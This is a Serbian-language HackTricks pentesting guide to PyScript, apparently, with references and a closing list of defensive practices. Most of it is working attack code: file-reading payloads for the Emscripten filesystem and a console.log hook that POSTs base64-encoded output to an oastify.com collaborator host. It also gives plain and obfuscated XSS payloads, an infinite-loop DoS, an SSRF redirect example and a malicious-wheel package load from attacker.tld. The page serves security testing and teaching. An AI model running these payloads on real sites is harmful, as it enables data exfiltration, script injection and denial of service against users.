# Pyscript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="vodič-za-pyscript-pentesting"></span><span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>Vodič za pentestiranje pomoću PyScript-a

PyScript je novi radni okvir razvijen za integraciju Python-a u HTML, tako da može da se koristi zajedno sa HTML-om. U ovom kratkom vodiču saznaćete kako da koristite PyScript za potrebe penetracionog testiranja.

### <span class="translation-source-anchor" id="izbacivanje--preuzimanje-datoteka-iz-emscripten-virtuelnog-memorijskog-sistema-datoteka"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Izvlačenje / preuzimanje datoteka iz Emscripten-ovog virtuelnog sistema datoteka:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Kod:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Rezultat:

![PyScript vodič za pentestiranje - Ispisivanje / preuzimanje datoteka iz Emscripten virtuelnog memorijskog sistema datoteka: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-praćenje-konzole"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[OOB eksfiltracija podataka iz Emscripten virtuelnog memorijskog sistema datoteka (praćenje konzole)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Kod:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Rezultat:

![Izvlačenje / preuzimanje datoteka iz Emscripten virtuelnog memorijskog sistema datoteka - OOB eksfiltracija podataka iz Emscripten virtuelnog memorijskog sistema datoteka (praćenje konzole): Cross Site Scripting...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-obični"></span><span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>Cross Site Scripting (uobičajeni)

Kod:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Rezultat:

![OOB eksfiltracija podataka iz Emscripten-ovog virtuelnog memorijskog sistema datoteka (praćenje konzole) - međusajtno skriptovanje (obično): međusajtno skriptovanje (obfuskovani Python)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>Međusajtno skriptovanje (obfuskovani Python)

Kod:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Rezultat:

![Cross Site Scripting (obično) - Cross Site Scripting (obfuskirano u Python-u): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>Cross Site Scripting (JavaScript obfuskacija)

Kod:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Rezultat:

![Cross Site Scripting (obfuskovan Python) - Cross Site Scripting (obfuskacija JavaScript-a): DoS napad (beskonačna petlja)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>DoS napad (beskonačna petlja)

Kod:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Rezultat:

![Skriptovanje između sajtova (JavaScript obfuskacija) - DoS napad (beskonačna petlja):...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="nove-ranjivosti-i-tehnike-20232025"></span><span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>Nove ranjivosti i tehnike (2023-2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-putem-nekontrolisanih-preusmeravanja-cve-2025-50182"></span><span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>Falsifikovanje zahteva na strani servera putem nekontrolisanih preusmeravanja (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` zanemaruje parametre zahteva `redirect` i `retries` kada se koristi sa Pyodide transportom u pregledaču. Ako napadač može da utiče na ciljne URL-ove, kod može da prati preusmeravanja na druge domene čak i kada od urllib3 traži da ih onemogući, čime se podrivaju mere zaštite od SSRF-a.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Pređite na `urllib3 >= 2.5.0` za Node.js, ali se ne oslanjajte na urllib3 za onemogućavanje preusmeravanja u pregledačima; umesto toga, proverite odredišta ili ih stavite na listu dozvoljenih pre slanja zahteva.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="proizvoljno-učitavanje-paketa-i-supply-chain-napadi"></span><span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>Učitavanje proizvoljnih paketa i napadi na lanac snabdevanja

Pyodide konfiguracija u PyScript-u prihvata proizvoljne URL-ove wheel paketa u `packages`; ako napadač može da izmeni ili ubaci tu konfiguraciju, naredni import može da izvrši Python kod pod kontrolom napadača u pregledaču žrtve.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide može da instalira wheel pakete napisane isključivo u Pythonu sa proizvoljnih URL adresa, bez WebAssembly verzije paketa.<sup>[[6]](#references)</sup> Zadržite ovu konfiguraciju pod kontrolom programera, dozvolite samo tačno navedene nazive paketa ili URL adrese i proveravajte heš vrednosti udaljenih wheel paketa tokom izgradnje ili postavljanja.

### <span class="translation-source-anchor" id="promene-sanitizacije-output-a-2023"></span><span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>Promene u sanitizaciji izlaza (2023+)

* U implementaciji 2022.05.1 koja se koristi u starijim primerima, `print()` ispisuje izlaz `text/plain` bez zamene specijalnih HTML znakova i zato je podložan XSS-u.<sup>[[8]](#references)</sup>
* Aktuelna pomoćna funkcija `display()` **podrazumevano zamenjuje specijalne HTML znakove** u običnim stringovima; neobrađeni označni kod mora biti obavijen u `pyscript.HTML()`.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

Koristite `display()` za nepouzdane ulazne podatke i ne prosleđujte nepouzdane stringove funkciji `HTML()`.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>Najbolje prakse za odbranu

* **Redovno ažurirajte pakete** – koristite `urllib3 >= 2.5.0` u Node.js-u i zasebno proverite pretpostavke o preusmeravanjima u pregledaču.<sup>[[4]](#references)</sup>
* **Ograničite izvore paketa** – dozvolite samo odobrene nazive paketa na PyPI-ju ili tačno određene pouzdane URL-ove i proveravajte sažetke udaljenih wheel paketa tokom izgradnje ili primene.<sup>[[5]](#references)[[6]](#references)</sup>
* **Ojačajte politiku bezbednosti sadržaja** – zabranite JavaScript unutar stranice (`script-src 'self' 'sha256-…'`) kako umetnuti blokovi `<script>` ne bi mogli da se izvrše.
* **Zabranite tagove `<py-script>` / `<script type="py">` koje dostavljaju korisnici** – sanitizujte HTML na serveru pre nego što ga prikažete drugim korisnicima.
* **Izolujte workere** – ako vam nije potreban sinhroni pristup DOM-u iz workera, uključite opciju `sync_main_only` da biste izbegli `SharedArrayBuffer` i povezane zahteve za CORS zaglavlja.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="литература"></span><span class="translation-source-anchor" id="references"></span>Literatura

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [Dokumentacija za ugrađene funkcije PyScript-a – `display` i `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - Umetnost povezivanja ranjivosti (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [Bezbednosno obaveštenje za urllib3 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [Dokumentacija za konfiguraciju PyScript-a – paketi i `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – Učitavanje paketa](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [Implementacija `pyscript.py` u PyScript-u 2022.05.1](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
